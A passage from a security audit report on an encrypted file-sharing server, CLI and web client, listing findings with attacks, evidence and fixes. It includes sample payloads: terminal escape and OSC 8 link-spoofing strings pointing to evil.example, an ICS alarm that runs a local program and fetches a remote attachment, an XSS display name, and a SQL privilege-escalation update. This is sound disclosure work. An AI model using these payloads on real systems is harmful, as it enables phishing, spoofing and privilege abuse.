- Where: eds-quarkus/src/main/webui/src: session.ts:121-124 (`sessionEnded()` only clears the session and fires `eds-logout`) versus session.ts:105-115 (`logout()` calls `forgetDownloads`); downloads.ts:20-33, 451-470 (the staged file is decrypted content in OPFS, removed only by forgetDownloads, Discard and after saving); staging.ts
- Attacker position: Someone with later access to the same browser profile (shared computer, kiosk, stolen unlocked device), or any script later running in the origin.
- Attack: A victim downloads or previews a large chamber file; the session expires, the stone answers 401, or the tab is closed. The decrypted file stays in OPFS and its details in IndexedDB until the same Member logs out on purpose; nothing is encrypted at rest there.
- Evidence: Reading only: `sessionEnded()` has no call to `forgetDownloads`; the header comment of downloads.ts says the staged file is deleted "at logout".
- Impact: Plaintext of end-to-end encrypted content remains on the device after the session is gone, which defeats the point of E2E chambers on shared devices.
- Suggested fix: Run the same cleanup in sessionEnded() and on `pagehide` for unfinished chamber transfers; sweep `rune-downloads` at start-up when there is no session; or stage the ciphertext and decrypt only when streaming to the save target.

### CLI-1: Tolk shows remote text unsanitised: terminal escape injection in non-interactive output, OSC 8 hyperlinks and SGR styling in the TUI

- Severity: Medium (see note)
- Status: Fixed (002936da): one sanitiser for remote text at the model boundary and at the output points, also in the TUI.
- Confirmation: CONFIRMED (PoC)
- Found by: OPS-1, OPS-2; PoC folders: `.claude/scratch/review/ops/`
- Severity note: Both Medium. Merged because the fix is the same: one sanitiser for remote strings at the model boundary (OPS-1 CLI output, OPS-2 TUI).
- Where: eds-cli/internal/commands/env.go:94-105 (`say`, `note`, `fail` print remote text raw); output in commands/{rooms,files,featureuse,transfer}.go; internal/ws/ws.go:77 (`CloseError.Reason` from the server); TUI: tui/chatpane.go, rooms.go, filespane.go (message, room and file text goes into the screen buffer unstripped; `stripStyle` only on selected lines, tui/overlay.go:44 and rooms.go:147). The server accepts ESC and other control characters in Circle names, file names and calendar titles (INPUT-1)
- Attacker position: Member (or Circle administrator) of a room the victim reads with Tolk, or a hostile stone.
- Attack: CLI: create a room/file/calendar entry whose name holds `\x1b]0;...\x07`, `\x1b[2J`, `\x1b[31m`, OSC 52; the victim runs `tolk rooms`, `tolk ls room`, `tolk calendar`, `tolk get`. TUI: send the chat message `hello \x1b]8;;http://evil.example/\x07[click-trusted-link]\x1b]8;;\x07 end` to someone in `tolk chat`.
- Evidence: `POST /circles {"circleName":"room\u001b[31mRED\u001b]0;PWNED-TITLE\u0007\u001b[2J"}` then `tolk rooms | cat -v` printed `room^[[31mRED^[]0;PWNED-TITLE^G^[[2J  Administrator`; `tolk ls plain` printed `evil^[]0;FILEPWN^G^[[2J.txt`; `tolk calendar` printed the title with raw ESC and a raw CR/LF split of the line; `tolk get` printed `Downloaded ev^[]0;GETPWN^G^[[31m.txt ...` (stderr, raw); `--output json` is safe. TUI (pty): the output stream contained `\x1b]8;;http://evil.example/` ... `\x1b]8;;` around `[click-trusted-link]` (`ops/pty2.py`, `ops/tui2.out`); OSC 0/52 and `\x1b[2J` were swallowed by the renderer, SGR colours and OSC 8 links pass. PoCs: `ops/pty.py`, `ops/pty2.py`.
- Impact: CLI: a hostile member can set the victim's window title, clear or redraw the screen to spoof output (fake "Downloaded" or prompts), write the clipboard on terminals allowing OSC 52. TUI: link spoofing (visible text hides the real target, phishing), colour and style spoofing of names and system lines.
- Suggested fix: One output chokepoint replacing C0/C1 control characters (except \n and \t where meant) in every remote string for text output (`say`/`note`/`fail`/`printHelp` tables), and `ansi.Strip` plus removal of remaining control characters before text enters lipgloss/ultraviolet, at the model boundary rather than per pane; reject control characters in Circle names, file names and entry titles on the server (INPUT-1).

### CLI-2: Plain `http://` stone URLs to any host are accepted silently; the passphrase then crosses the network in clear

- Severity: Medium
- Status: Fixed (002936da): plain http to a non-loopback host needs `--insecure-http` or `TOLK_ALLOW_HTTP=true`.
- Confirmation: CONFIRMED (PoC)
- Found by: OPS-4; PoC folders: `.claude/scratch/review/ops/`
- Severity note: Single report.
- Where: eds-cli/internal/commands/stones.go:25-45 (`normaliseURL` accepts `http` for every host); internal/client/client.go:48 (default `http.Client`, follows redirects, no scheme check); internal/ws/ws.go:94-98 (`ws://`)
- Attacker position: Network attacker between Tolk and the stone, when the person types or is given an `http://` URL (or a proxy or redirect leads there).
- Attack: `tolk register stone x --url http://203.0.113.9 ...` is accepted with no warning; the next login sends the account passphrase and then the Bearer token in clear.
- Evidence: `Registered the stone "evil" (http://203.0.113.9/api/v1 as a).` with `--no-check`, no warning on stderr. No `InsecureSkipVerify` anywhere (good), but no guard against HTTP either. PoC: `ops/`.
- Impact: Passphrase and session theft and tampering with every answer, which Tolk's chamber logic cannot fix for rooms.
- Suggested fix: Refuse `http://` except loopback, or require an explicit `--allow-insecure` flag stored with the stone and shown in `tolk stones`; do not follow https-to-http redirects.

### AUTH-9: Pending invitations reserve a name for 7 days, are unlimited, and block the System Administrator

- Severity: Low
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: BLACKBOX-6; PoC folders: `.claude/scratch/review/blackbox/`
- Severity note: Single report.
- Where: ProcessMemberManager.java:231-243, 278-305 (`invitedAccount` stores a Member row per pending invitation; no cap per inviter)
- Attacker position: Any Circle administrator (anyone can become one, AUTH-7).
- Attack: Invite `ceo`; then the System Administrator creates `ceo`: refused "An Account with the requested AccountName already exist". 60 invitations in 12 s by one standard user, all 200.
- Evidence: Rune-stone run: u1 invited `ceo` and `bulk0..59`; `fetchMembers` then listed all of them (77 members) to every Member. PoC: `blackbox/` (t-runs on the rune stone).
- Impact: Name squatting of real people's names, pollution of the member list seen by everyone, unbounded rows (each call costs the attacker about 200 ms).
- Suggested fix: Cap pending invitations per inviter and per stone, let the System Administrator replace or cancel a pending invitation, hide pending invitations from `fetchMembers` (ACCESS-3).

### ACCESS-3: Every Member sees every account, including pending invitations, the first administrator and who must still change the passphrase

- Severity: Low (see note)
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: AUTHZ-5, CRYPTO-6 (partly); PoC folders: `.claude/scratch/review/authz/`, `.claude/scratch/review/crypto/`
- Severity note: Single report (CRYPTO-6 names the same exposure as a lock-out helper).
- Where: eds-core/.../managers/FetchMemberManager.java:perform (~70-95, branch without `memberId`): returns every account, no setting applies (the doc of `FETCH_MEMBER` says "some settings may limit the listing"; `eds.show.trustees` limits only the Circles of one account); `GET /members/{id}` works for pending-invitation rows too
- Attacker position: Authenticated Member of no Circle.
- Attack: `GET /members`.
- Evidence: erin (no Circle) gets all accounts with role, `firstAdministrator`, `mustChangePassphrase`, display name, and `nobody_x`, which only has a pending invitation (marker row, `publicKey: None`). PoC: `authz/` (t-runs).
- Impact: A directory of all accounts and all pending invitations to every Member; the first System Administrator (holder of the MasterKey operation) is identified, and accounts with an administrator-known passphrase (`mustChangePassphrase`) are the best guessing targets; names feed AUTH-1/AUTH-2 and INPUT-1.
- Suggested fix: Leave out pending invitations and `firstAdministrator`/`mustChangePassphrase` for non-administrators; offer a setting to list only Members who share a Circle.

### ACCESS-4: A fresh stone is claimed by the first request that carries credentials, and that account becomes the System Administrator

- Severity: Low (see note)
- Status: Fixed (04298471): the claim needs a one-time claim code (`PLAN.md`, "A one-time claim code for a fresh stone"; `SECURITY.md`; `RUNNING.md`, "The System Administrator"). The rule stays that the first to claim is the System Administrator. A stone which isn't a test stone and has no accounts takes `EDS_CLAIM_CODE`, or prints a random 128-bit code once in its log; the request carries it as `claimCode`; without it the answer is that of an unknown account. The gate is in `AbstractManager.claimStone` (every request with credentials) and `MasterKeyManager.checkPermitted` (before the MasterKey source is read). The text below is the finding as it was found.
- Confirmation: CONFIRMED (PoC)
- Found by: AUTHZ-9, CRYPTO-21, BLACKBOX-11; PoC folders: `.claude/scratch/review/authz/`, `.claude/scratch/review/crypto/`, `.claude/scratch/review/blackbox/`
- Severity note: Info (AUTHZ-9, CRYPTO-21), Low (BLACKBOX-11); kept at the range the reports gave, Low as the highest. Owner decision: the first to claim a fresh stone is the System Administrator, documented. Flagged for these reasons: (1) the owner who starts a stone on a reachable address races everyone who can reach it, and there is no bootstrap secret; (2) any request carrying credentials claims it, including a health probe or a monitoring script that logs in; (3) on a locked fresh stone the claimant also chooses the MasterKey source through /masterKey (a file: or https: URL), so they decide the key protection of everything, not only who administers; (4) the claim itself is sound: 8 parallel claims gave exactly one winner (also over two stones on one database) and a weak passphrase is refused (406), so (1) to (3) are the only gaps.
- Where: AbstractManager.claimStone / verifyAccountHere; MasterKeyManager.checkPermitted and perform (a locked fresh stone also lets the claimer choose the MasterKey source URL, see CRYPTO-2)
- Attacker position: Anonymous network client who reaches a new stone before its owner.
- Attack: `POST /members/login {accountName:"probe", credential:<strong passphrase>}` on a stone without accounts (also `fetchMembers`, `fetchCircles`, or any request with credentials). On a locked fresh stone the same request through `POST /masterKey` also chooses the MasterKey source (a `file:` or `https:` URL; blind SSRF, see CRYPTO-2).
- Evidence: `probe` became ADMIN with `firstAdministrator` (AUTHZ run; BLACKBOX run 2: `login probe` -> 200, `fetchMembers` shows `probe` as ADMIN). BLACKBOX run 3: 8 simultaneous claims gave exactly one 200; DATA review: 5 logins at each of two stones on a fresh database gave exactly one System Administrator; a weak passphrase is refused (406). PoCs: `authz/setup.py`, `blackbox/`, `crypto/stone2.log`.
- Impact: Whoever is first owns the stone: the administration and, on a locked fresh stone, the MasterKey source and so the protection of all data. Fine behind a private network; a window on an exposed deployment, and a monitoring script that logs in can close it by accident in the wrong hands or claim it for the wrong account.
- Suggested fix: Optional hardening, owner decides (not required fixes): a one-time claim token printed at first start, or the MasterKey secret, required for the claim; restrict the claim to the management interface or loopback; a startup log line and an "unclaimed" health state so operators close the window. Document that any request with credentials claims a fresh stone.

### ACCESS-5: A Member can inject "files changed" notifications into any Circle whose id he knows

- Severity: Low
- Status: Fixed (b4007a18): a notification goes only to the Circles the action concerns.
- Confirmation: CONFIRMED (PoC)
- Found by: AUTHZ-3; PoC folders: `.claude/scratch/review/authz/`
- Severity note: Single report.
- Where: eds-core/.../ShareBean.java `circlesOf` (~380-395) and `processData` (~300-320): collects `request.getCircleId()`, the Circle of `dataId` and `request.getTargetCircleId()` and fires a `DataChange` for each after success; `targetCircleId` is not checked unless the action is COPY or MOVE; `SocketHub.dataChanged` sends `FILES` to everyone who joined the Circle and to other stones
- Attacker position: Member with WRITE in any Circle (c1) who knows the id of another Circle (c2), e.g. a former Member.
- Attack: `POST /data/addData` with `circleId` c1 (valid), `targetCircleId` c2 (foreign), a new name, some data; also `PUT /data/{id}` with `targetCircleId`.
- Evidence: `python3 authz/poc_files_forge.py`: Dave (c2, joined over the socket) receives `{"type":"FILES","circleId":"<c2>","dataId":"<id of the object in c1>"}`.
- Impact: Forged change notifications in a Circle one does not belong to (clients refetch: load and confusion); the id of a Data Object of c1 is handed to the members of c2. No data read or written.
- Suggested fix: Add `targetCircleId` to the announced Circles only for COPY and MOVE, and build the list from the Circles the request actually changed after success.

### CRYPTO-4: The sealed author of a feature entry is not bound to the entry

- Severity: Low
- Status: Open
- Confirmation: SUSPECTED (needs a database write to prove: copy `eds_entries.author` from one row to another with SQL and watch authorship and the rights that follow change)
- Found by: CRYPTO-13; PoC folders: `.claude/scratch/review/crypto/`
- Severity note: Single report.
- Where: managers/EntrySeals.java:sealAuthor/tryOpenAuthor (AAD = `eds/entry/author|` + circleId only)
- Attacker position: Someone who can write the database but holds neither the MasterKey nor a Circle Secret, and is a Member of the Circle.
- Attack: All authors of a Circle are sealed with the same subkey and AAD, so a sealed author can be copied between entries; the stone opens it and treats the entry as written by that Member (who may change/remove their own entries). The attacker copies a blob of their own entry over another's.
- Evidence: Reading only. Contrast: Data Objects (circle, object id, key id), Trustee secrets (circle, member) and Circle key wraps (circle, member, key id) are bound correctly.
- Impact: Integrity gap in authorship and, through it, in the rule "author or administrator may change/remove".
- Suggested fix: Add the entry's external id to the AAD (and the subkey label); re-seal on rotation as now.

### CRYPTO-5: One MasterKey wrap key with random 96-bit nonces for everything, and no way to rotate the MasterKey

- Severity: Low
- Status: Open
- Confirmation: SUSPECTED (design reading; no rotation code exists)
- Found by: CRYPTO-16; PoC folders: `.claude/scratch/review/crypto/`
- Severity note: Single report.
- Where: Crypto.java:sealWithMasterKey (random nonce, one AES-256-GCM key), MasterKey.java (`version` stored and in the AAD; MasterKeyManager: "The MasterKey is never changed")
- Attacker position: Owner of a leaked MasterKey source; long-term operation.
- Attack: All member salts, private-key outers, Circle key wraps, download tokens and invitation grants are sealed with the same key and random nonces; NIST SP 800-38D allows 2^32 invocations per key with random IVs (download tokens are made per media request, so the count grows). A leaked MasterKey source cannot be replaced: the outer layer would have to be re-wrapped for every account, session and Trustee; none of that exists.
- Evidence: Code reading only.
- Impact: Recovery from a MasterKey leak is impossible short of rebuilding the stone; the version in the AAD makes a changed version unreadable.
- Suggested fix: Derive a per-purpose sub-key per record (HKDF with row id and random salt) or use XChaCha/SIV for the outer layer; implement MasterKey rotation (re-wrap by version) before go-live, since the schema is frozen afterwards.

### AVAIL-4: No read/idle timeout and no connection cap: slow-request (slowloris) connections stay open indefinitely

- Severity: Low
- Status: Fixed (703ce1c1), with gaps: idle (5 minutes) and read timeouts are set; there is NO limit of the connections open at once (the limit of 500 which was set stopped a stone in a load test after about five minutes with some 36 open, so it was removed: the reason is not understood), and Vert.x has no header-read timeout, so a drip-fed client keeps a connection until the idle timeout.
- Confirmation: CONFIRMED (PoC)
- Found by: HTTP-4; PoC folders: `.claude/scratch/review/http/`
- Severity note: Single report.
- Where: eds-quarkus/src/main/resources/application.properties (no quarkus.http.idle-timeout, read-timeout, quarkus.http.limits.max-connections)
- Attacker position: Anonymous network client.
- Attack: Open connections and send an incomplete request line/headers, or headers promising a body that never comes.
- Evidence: Partial header, headers-done-body-not-sent and zero-byte connections were all still open after 25 s; 900 held connections, server fds 945, `/version` still answered in 0.01 s (fd limit 524288 here; in a container maybe 1024). 40/120/300 stalled uploads did not starve the stone. PoC: `http/stall.py`.
- Impact: File-descriptor exhaustion on a stone published without a proxy; the design says a proxy is in front, which absorbs it. Quarkus default idle timeout is 30 minutes.
- Suggested fix: Set `quarkus.http.idle-timeout` to 30-60 s (WebSocket ping/pong and slow uploads need care), `quarkus.http.limits.max-connections`, and a header read timeout.

### AVAIL-5: Unauthenticated requests may carry a credential of up to the body limit (about 16 MiB)

- Severity: Low
- Status: Fixed (703ce1c1): a credential is at most 1024 bytes, checked before anything is derived.
- Confirmation: CONFIRMED (PoC)
- Found by: CRYPTO-17; PoC folders: `.claude/scratch/review/crypto/`
- Severity note: Single report.
- Where: eds-api/.../requests/Authentication.java:validate (`checkNotNullOrEmpty` only), Crypto.generateSecretChars (a char[] copy), Crypto.derivePasswordKey
- Attacker position: Anonymous.
- Attack: Login with an 8 MiB passphrase for an existing account.
- Evidence: `0.001 MB 0.24s`, `1 MB 0.24s`, `8 MB 0.35s` (each 401 after the PBKDF2); 15 MB hit the body limit (connection reset). PoC: `crypto/`.
- Impact: Each request holds several copies of up to 16 MiB (JSON string, byte[], char[]) while waiting for a PBKDF2 place, so parallel requests multiply memory use before any authentication.
- Suggested fix: Refuse credentials above a few hundred bytes before taking a place.

### AVAIL-6: No limit on the number of entries in `secrets` (10,000 accepted, duplicates accepted)

- Severity: Low
- Status: Fixed (703ce1c1): at most 500 secrets per request, no duplicates.
- Confirmation: CONFIRMED (PoC)
- Found by: BLACKBOX-10; PoC folders: `.claude/scratch/review/blackbox/`
- Severity note: Single report.
- Where: eds-core/.../managers/ProcessTrusteeManager.java:193-217 (`PUT /circles/{id}/secrets`)
- Attacker position: Circle administrator (anyone can become one, AUTH-7).
- Attack: `PUT /circles/{id}/secrets` with 10,000 entries for the same Member.
- Evidence: `200 "The secrets of 10000 Trustee(s) ... were successfully set."` (two entries for one Member also accepted, last wins). PoC: `blackbox/`.
- Impact: One 16 MiB request does thousands of seal operations and database writes while the Circle is locked.
- Suggested fix: Reject duplicates and cap the list to the number of Trustees of the Circle.

### INPUT-2: Settings are not validated: session and invitation values break every login or make Sessions endless; PBKDF2 iterations may be 1000 to 999,999,999

- Severity: Low (see note)
- Status: Fixed (703ce1c1): ranges for the session, invitation, token, iteration and size settings, checked when set.
- Confirmation: CONFIRMED (PoC)
- Found by: CRYPTO-10, CRYPTO-11, BLACKBOX-8 (partly); PoC folders: `.claude/scratch/review/crypto/`, `.claude/scratch/review/blackbox/`
- Severity note: Both Low. Reachable by any ADMIN-role account (ACCESS-1) or with a stolen administrator Session (AUTH-4). The raw exception text half of CRYPTO-10/BLACKBOX-8 is INPUT-3.
- Where: managers/SettingManager.java:checkAllowedValues (:193-247; SESSION_TIMEOUT in no case, INVITATION_TIMEOUT/DOWNLOAD_TOKEN_LIFETIME only checkNumber without range, custom keys without length check), :69 (MIN_PBE_ITERATIONS = 1000), :301-306 (checkIterations up to 9 digits), :326-329; model/Settings.java:243-245 (`Integer.valueOf`); Settings.getPasswordIterations
- Attacker position: Any administrator (also non-first ones).
- Attack: `POST /settings {"eds.session.timeout.minutes":"abc"}`, `"99999999999"`, `"-5"`, `"0"`, `"2000000000"`; iterations 1000, 5,000,000 or 999,999,999; a custom key with a 1,000,000-character value.
- Evidence: After `abc` and `99999999999`: `login: 500 For input string: "abc"` (every login fails until fixed through an existing session); `-5` and `0`: login 200 but the Session is refused at once (401); `2000000000` (about 3800 years): never expires in practice. Iterations 1000: `weak1 login time 0.013 s` against 0.2 s at 210000; 5,000,000: 4.5 s per unknown-name login; 999,999,999 is about 15 minutes of CPU per request and holds a PBKDF2 place (AVAIL-2 becomes a one-request denial of service). Custom key with 1,000,000 characters: 500 with the SQL statement (INPUT-3). Settings do reject non-numeric/out-of-range values for the lock, window and place settings. PoCs: `crypto/`, `blackbox/` settings runs.
- Impact: A mistake or a hostile administrator can brick logins, void the Session expiry guarantee, weaken all newly set passphrases 200-fold (visible only in the account row) or cripple the login path.
- Suggested fix: Range-check every numeric setting (for example SESSION_TIMEOUT 5-1440 minutes, iterations floor 210000 and ceiling about 5,000,000, and cap the dummy derivation to the same ceiling), validate custom keys against the column length (256).

### INPUT-3: Unhandled errors return raw exception text (SQL statement, NullPointerException message); a null pageSize gives a 500

- Severity: Low (see note)
- Status: Fixed (703ce1c1): unexpected errors give a fixed message with a reference; a null pageSize is a validation error.
- Confirmation: CONFIRMED (PoC)
- Found by: BLACKBOX-8, CRYPTO-10 (partly); PoC folders: `.claude/scratch/review/blackbox/`, `.claude/scratch/review/crypto/`
- Severity note: Low (BLACKBOX-8, CRYPTO-10). Contradiction: HTTP review (2178 fuzzed requests incl. null) saw no 5xx or exception text and said the echo path could not be triggered; BLACKBOX-8 triggered it. The answer is HTTP 200 with returnCode 500 in the body, so a fuzzer that judged by HTTP status would miss it; the unboxing is confirmed by reading the code.
- Where: eds-core/.../services/CommonService.java:175-178, 187 (`catch (RuntimeException e)` -> `new EDSResponse(ReturnCode.ERROR, e.getMessage())`), SocketHub:818; eds-api/.../requests/FetchDataRequest.java:77, 227 and AbstractRequest.checkIntegerWithMax(int ...) (an `Integer pageSize` of null is unboxed), FetchDataManager.java:94
- Attacker position: System Administrator or ADMIN (settings); any Member (fetchData).
- Attack: `POST /settings {"settings":{"eds.xeds.xeds.xeds.xeds.x":"<1,000,000 chars>"}}`; `POST /data/fetchData {"credential":<session>,"credentialType":"SESSION","pageSize":null}`; a bad `eds.session.timeout.minutes` (INPUT-2).
- Evidence: Settings: `returnCode 500 "could not execute statement [Value too long for column "SETTING CHARACTER VARYING(256)" ... SQL statement: insert into eds_settings (added,altered,name,setting,id) values (?,?,?,?,default) [22001-240]]"`; fetchData: `returnCode 500 'Cannot invoke "java.lang.Integer.intValue()" because "this.pageSize" is null'` (HTTP 200); login after a bad timeout: `500 For input string: "abc"`. PoCs: `blackbox/`, `crypto/`.
- Impact: Schema and implementation leak in responses, 500s in the logs; the same path returns persistence messages for other failures.
- Suggested fix: Return a fixed message with a correlation id for unexpected RuntimeExceptions and log the detail only; treat a null `pageSize` as the default or 406; validate settings (INPUT-2).

### INPUT-4: Circle names are an existence oracle across the stone

- Severity: Low (see note)
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: BLACKBOX-9; PoC folders: `.claude/scratch/review/blackbox/`
- Severity note: Single report. Kept separate from AUTH-3 and ACCESS-3: a different object (Circle names, authenticated) and a different fix (uniqueness scope).
- Where: eds-core/.../managers/ProcessCircleManager.java:285 (name conflict answer on create and rename)
- Attacker position: Any authenticated Member.
- Attack: `POST /circles/createCircle` or `PUT /circles/{id}` with a guessed name.
- Evidence: `VC`, `vc`, `Forced` -> `404 A Circle with the requested name already exists.`; `NoSuchCircleName1` -> created. With the default `eds.show.trustees=false` a Member should not see other Circles. PoC: `blackbox/`.
- Impact: Probe for private Circle names (case-insensitive) and so for topics and groups.
- Suggested fix: Scope uniqueness to the creator or accept the already-documented open item (hide room names, unique per Name Key); at least rate-limit these two operations.

### INPUT-5: API (JSON) responses carry no Cache-Control or X-Content-Type-Options; only the PWA paths and the content endpoint get security headers

- Severity: Low (see note)
- Status: Fixed (703ce1c1): `Cache-Control: no-store`, `nosniff`, `Referrer-Policy`, `X-Frame-Options` and a CSP on every /api response.
- Confirmation: CONFIRMED (PoC)
- Found by: HTTP-10, RUNE-5, BLACKBOX-12 (partly); PoC folders: `.claude/scratch/review/http/`, `.claude/scratch/review/rune/`, `.claude/scratch/review/blackbox/`
- Severity note: HTTP-10 Low, BLACKBOX-12 Low, RUNE-5 Info; kept Low. The CSP connect-src half of BLACKBOX-12 is WEB-4.
- Where: application.properties:96-104 (filters `pwa` matching `/(?!api/|q/).*`, `fresh`, `kept`); REST responses from CommonService.runRequest; 404 pages of unknown paths carry a reduced CSP from another filter
- Attacker position: Shared cache / local user of a browser or proxy; hostile content.
- Attack: Inspect the headers of `/members/login`, `/members/fetchMembers` (vault, public keys), `GET /data/{id}`, `POST /api/v1/version`.
- Evidence: `curl -si -XPOST .../members/login` -> only `content-length` and `Content-Type: application/json`; no nosniff on `POST /api/v1/version`. The content endpoints do send `Cache-Control: private, no-store`, nosniff, a locked-down CSP, CORP same-origin, `Referrer-Policy: no-referrer` (DataService.java:272-278).
- Impact: Login responses (session token) and vault data may be stored by an intermediary or browser cache in odd setups; hardening only (POST responses are normally not cached, JSON is not sniffed by modern browsers).
- Suggested fix: A JAX-RS response filter adding `Cache-Control: no-store` and `X-Content-Type-Options: nosniff` to everything under /api/v1.

### INPUT-6: A Member's `publicKey` is stored unvalidated

- Severity: Low (see note)
- Status: Open (partly fixed in b4007a18): the public key must be text of an encoded key only (pattern and length); it is not parsed as a key of the stone's algorithm because the client convention is not an algorithm key.
- Confirmation: CONFIRMED (PoC)
- Found by: BLACKBOX-13; PoC folders: `.claude/scratch/review/blackbox/`
- Severity note: Single report; the names half is INPUT-1.
- Where: eds-core/.../managers/ProcessMemberManager.java:639, 840 (`setMemberKey(request.getPublicKey())`)
- Attacker position: Any Member.
- Attack: `updateMember {publicKey:"junk", displayName:"<img src=x onerror=alert(1)>"}`.
- Evidence: Both 200; `trustees` of a Circle later returned `"publicKey": "junk"` for that Member. PoC: `blackbox/`.
- Impact: Other clients that wrap secrets to this key fail or are misled; see also INPUT-9 (the marker row of an invitation has an invalid key too).
- Suggested fix: Parse and size-check the public key as a key of the declared algorithm; keep output escaping in clients (tests with these strings).

### INPUT-7: Documented rule "the new account name is not `admin`" is not implemented

- Severity: Low
- Status: Fixed (b4007a18): a rename to `admin` is refused; the documentation no longer claims the System Administrator rename is refused.
- Confirmation: CONFIRMED (PoC)
- Found by: AUTHZ-4; PoC folders: `.claude/scratch/review/authz/`
- Severity note: Single report.
- Where: ProcessMemberManager.updateOwnAccountName (~585): only checks that the name is free; the API doc of `updateMember` says 405 ILLEGAL_ACTION "The System Administrator account is renamed, or the new name is `admin`"
- Attacker position: Authenticated Member.
- Attack: `POST /members/updateMember` with passphrase credentials and `newAccountName: "admin"`.
- Evidence: `{'returnCode': 200, "The Member 'admin' was successfully updated."}`, then login as `admin` works; renamed back with another passphrase update. The rename of the first System Administrator is allowed too (the stone treats it as the first account, not by name: doc mismatch only). PoC: `authz/`.
- Impact: Any Member can take a name that looks like an administrator account (phishing in a Circle, support impersonation) where the doc promises it is refused.
- Suggested fix: Enforce the documented rule (reserve `admin` and similar names case-insensitively, after the INPUT-1 normalisation) or fix the documentation.

### DATA-2: A Circle can be left without any Administrator (the last Administrator may remove or demote themselves)

- Severity: Low
- Status: Fixed (b4007a18): the last Administrator of a Circle can not leave, be removed, demoted, deleted or invalidated.
- Confirmation: CONFIRMED (PoC)
- Found by: DATA-3; PoC folders: `.claude/scratch/review/data/`
- Severity note: Single report.
- Where: ProcessTrusteeManager.java:~300-318 (removeTrustee refuses only when the Circle has at most one Trustee of any level); `findCircleNamesOfLastTrustee` for deleting a Member (ProcessMemberManager.java:789); alterTrustee (:128-150) has no check that an ADMIN is left
- Attacker position: The only Circle Administrator (by mistake or hostile), or any administrator racing another.
- Attack: Circle c1 with alice (ADMIN), bob (WRITE), carol (READ): `POST /trustees/removeTrustee {circleId, memberId: alice}` as alice -> 200. Demoting the last ADMIN with alterTrustee is likewise not refused (not run).
- Evidence: `The Trustee 'alice' was successfully removed from the Circle 'c1'.`; `select member_id, trust_level from eds_trustees` shows only WRITE and READ left. PoC: `data/`.
- Impact: Nobody can add or remove Members, alter levels or delete the Circle any more except the System Administrator (delete only); the Circle is unmanageable while its data keeps counting towards the ceiling. Not a confidentiality problem.
- Suggested fix: Refuse a removal, demotion or Member deletion that leaves no ADMIN trustee (under the Circle lock), like the last-Trustee rule.

### DATA-3: Roles, trust levels and settings are not authenticated in the database: a user with write access promotes themselves without any key

- Severity: Low
- Status: Fixed (f9ed7aa8): the rows of members, trustees, invitations and settings carry an HMAC under a key derived from the MasterKey; the recovery wrapper is under the seal too; Circle rotation due, features and entries are not sealed yet (see CRYPTO-4); rollback of a whole old row, deletion and a restored database are documented limits.
- Confirmation: CONFIRMED (PoC)
- Found by: DATA-5; PoC folders: `.claude/scratch/review/data/`
- Severity note: Single report.
- Where: eds-core/src/main/resources/META-INF/eds-schema.sql (eds_trustees.trust_level, eds_members.member_role, eds_settings); SECURITY.md claims protection against a database thief (read), not against a writer, but the channel is "held to what the database's own tables are held to"
- Attacker position: Database user with write access (not read-only).
- Attack: `update eds_trustees set trust_level='ADMIN' where member_id=5 and circle_id=1` (carol was READ); then carol: `rotateCircle` accepted and `addTrustee {alice, ADMIN}` succeeds.
- Evidence: Before `Only a Circle Administrator may perform this action.`, after `The Circle Secret ... is being rotated.` and `The Member 'alice' was successfully added as trustee`. PoC: `data/sql.sh`, `data/tamper.py`.
- Impact: Authorization state is only as safe as database write access. Content stays unreadable without the Members' keys, but write and administration rights can be raised and settings changed (not signed either).
- Suggested fix: Document the position; optionally seal trust_level and role with the MasterKey (MAC over member id, circle id and level) and check on read.

### DATA-4: Concurrent change of one object ends in a 500 (deadlock, stale row or foreign key violation) instead of a clean refusal

- Severity: Low
- Status: Open (partly fixed in b4007a18): a lost race answers SERVICE_BUSY (503) with a fixed message; there is no retry, and no deterministic test of the deadlock or stale-row case.
- Confirmation: CONFIRMED (PoC)
- Found by: DATA-6; PoC folders: `.claude/scratch/review/data/`
- Severity note: Single report.
- Where: ProcessDataManager.java:~190-210 (moveData: delete of the old metadata after the copy; the second of two concurrent moves fails at flush with `Unexpected row count (expected 1 but was 0)`), ~240-255 (deleteData deadlock with an overlapping move/copy/thumbnail), DataDao.deleteThumbnails vs thumbnail PUT (`metadata_parent_fk` violation)
- Attacker position: Authenticated Member with WRITE.
- Attack: `data/churn.py`: 6 workers doing add/upload/move/rename/copy/cross-circle move/delete/thumbnail on the same objects.
- Evidence: 3 x `/data/moveData ... 500` (`ARJUNA016053 Could not commit transaction`, `OptimisticLockException ... delete from eds_metadata`), 1 x `/data/deleteData 500` (`deadlock detected`), 4 x `metadata_parent_fk` violation; all rolled back. Afterwards the stored bytes of both Circles equalled the sum of the parts, no orphan rows, all 219 objects downloaded and decrypted, all `sanity_status` OK.
- Impact: Data stays consistent (constraints and rollback hold), but the answers are 500 with log noise, and a hostile Member can raise ERROR log volume and lock waits at will.
- Suggested fix: Map SQLState 40P01, 40001 and the stale-state exception to a retry/409 answer; take the content lock before the copy in move.

### WEB-2: Calendar export and re-export pass a peer's unknown iCalendar lines through unchanged (ATTACH, URL, VALARM with ACTION)

- Severity: Low
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: RUNE-1; PoC folders: `.claude/scratch/review/rune/`
- Severity note: Single report.
- Where: eds-quarkus/src/main/webui/src/features/calendar.ts:344-366 (parseEvent puts every unknown line, including nested VALARM blocks, into `other`), :496 (writeEvent writes `other` back), :521 (writeCalendar); components/calendar-pane.ts:1327 (the `.ics` download)
- Attacker position: Authenticated Member with write access to a Circle's calendar (hostile Circle member).
- Attack: Add a calendar entry whose ICS holds `ATTACH:https://evil.example/track.png`, `URL:https://evil.example/phish` and `BEGIN:VALARM / ACTION:PROCEDURE / ATTACH:file:///usr/bin/calc / TRIGGER:-PT5M / END:VALARM`. A victim uses "export calendar" and opens the `.ics` in a desktop calendar app.
- Evidence: `node rune/ics.mjs` (Node 24 imports calendar.ts): parseEvent then writeCalendar prints the ATTACH, URL and the whole VALARM block inside the exported VCALENDAR. In the browser the event shows as text only, no markup injected.
- Impact: Rune shows nothing wrong, but the exported file (with the Rune PRODID, which gives it undeserved trust) carries attacker-chosen properties into other software: calendar apps honouring ACTION:PROCEDURE/EMAIL, fetching ATTACH (tracking, SSRF-like), or showing URL links.
- Suggested fix: On export, ideally on parsing, allow only a whitelist (UID, DTSTAMP, DTSTART, DTEND, SUMMARY, LOCATION, DESCRIPTION, RRULE, X-EDS-*); drop nested components and anything with ATTACH, URL, ORGANIZER, ATTENDEE, ACTION.

